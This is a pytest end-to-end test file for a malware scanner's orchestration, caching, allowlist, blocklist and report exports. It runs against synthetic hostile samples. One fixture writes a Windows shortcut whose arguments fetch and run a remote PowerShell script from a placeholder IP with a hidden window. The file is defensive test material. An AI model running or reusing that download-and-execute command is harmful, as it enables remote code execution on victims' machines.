"""End-to-end tests for ScanOrchestrator, incremental caching, allowlist, blocklist, and exports."""

import hashlib
from pathlib import Path

from aegisscan.db import ScanDatabase
from aegisscan.engine import ScanOrchestrator
from aegisscan.models import BlocklistEntry, ScanConfig, ScanProfile, ScanStatus
from aegisscan.reporting import export_csv, export_html, export_json, export_sarif
from tests.fixtures_generator import (
    make_synthetic_lnk,
    make_synthetic_malicious_pdf,
    make_synthetic_minimal_pe,
    make_synthetic_obfuscated_ps1,
    make_synthetic_zip_bomb,
)


def test_full_directory_scan_incremental_and_exports(tmp_path: Path) -> None:
    target = tmp_path / "sample_corpus"
    target.mkdir()
    (target / "benign_readme.txt").write_text("Just a normal documentation file.\n", encoding="utf-8")
    (target / "fake_image.jpg").write_bytes(make_synthetic_minimal_pe())
    (target / "dropper.ps1").write_bytes(make_synthetic_obfuscated_ps1())
    (target / "tricky.pdf").write_bytes(make_synthetic_malicious_pdf())
    (target / "shortcut.lnk").write_bytes(
        make_synthetic_lnk(r"powershell.exe", "-w hidden Invoke-Expression http://198.51.100.12/a.ps1")
    )
    make_synthetic_zip_bomb(target / "bomb.zip", uncompressed_mb=6)

    # Also test local offline SHA-256 blocklist hit
    blocked_file = target / "blocked_artifact.bin"
    blocked_bytes = b"synthetic_known_bad_hash_payload_v1"
    blocked_file.write_bytes(blocked_bytes)
    blocked_sha = hashlib.sha256(blocked_bytes).hexdigest()

    db = ScanDatabase(tmp_path / "test.db")
    db.add_blocklist_hashes([BlocklistEntry(sha256=blocked_sha, family="TestFamily.Unit", source="pytest")])
    orch = ScanOrchestrator(db)

    cfg = ScanConfig(
        target_path=str(target),
        profile=ScanProfile.BALANCED,
        workers=1,
        incremental=True,
        verify_signatures=False,
    )
    rec1 = orch.run_scan_sync(cfg)
    assert rec1.status == ScanStatus.COMPLETED
    assert rec1.files_scanned == 7
    assert rec1.files_cached == 0
    assert (rec1.critical_count + rec1.high_count) >= 5
    assert rec1.clean_count >= 1

    # Second scan should hit the incremental SQLite cache for all 7 unchanged files!
    rec2 = orch.run_scan_sync(cfg)
    assert rec2.status == ScanStatus.COMPLETED
    assert rec2.files_cached == 7

    # Allowlist the blocked file's SHA-256 and confirm suppression on next scan
    db.add_allowlist("sha256", blocked_sha, "Unit test allowlist suppression")
    rec3 = orch.run_scan_sync(cfg)
    items, _ = db.query_file_results(rec3.scan_id, search="blocked_artifact.bin")
    assert len(items) == 1
    assert items[0]["allowlisted"] is True
    assert items[0]["risk_score"] == 0

    # Verify all 4 auditable export formats
    sarif = export_sarif(db, rec1.scan_id)
    assert sarif["version"] == "2.1.0"
    assert len(sarif["runs"][0]["results"]) >= 5

    json_rep = export_json(db, rec1.scan_id)
    assert json_rep["manifest"]["ruleset_sha256"] == rec1.ruleset_sha256
    assert json_rep["manifest"]["iocs_defanged"] is True

    csv_rep = export_csv(db, rec1.scan_id)
    assert "risk_score,risk_level,verdict" in csv_rep
    assert "fake_image.jpg" in csv_rep

    html_rep = export_html(db, rec1.scan_id)
    assert "<!DOCTYPE html>" in html_rep
    assert rec1.scan_id in html_rep
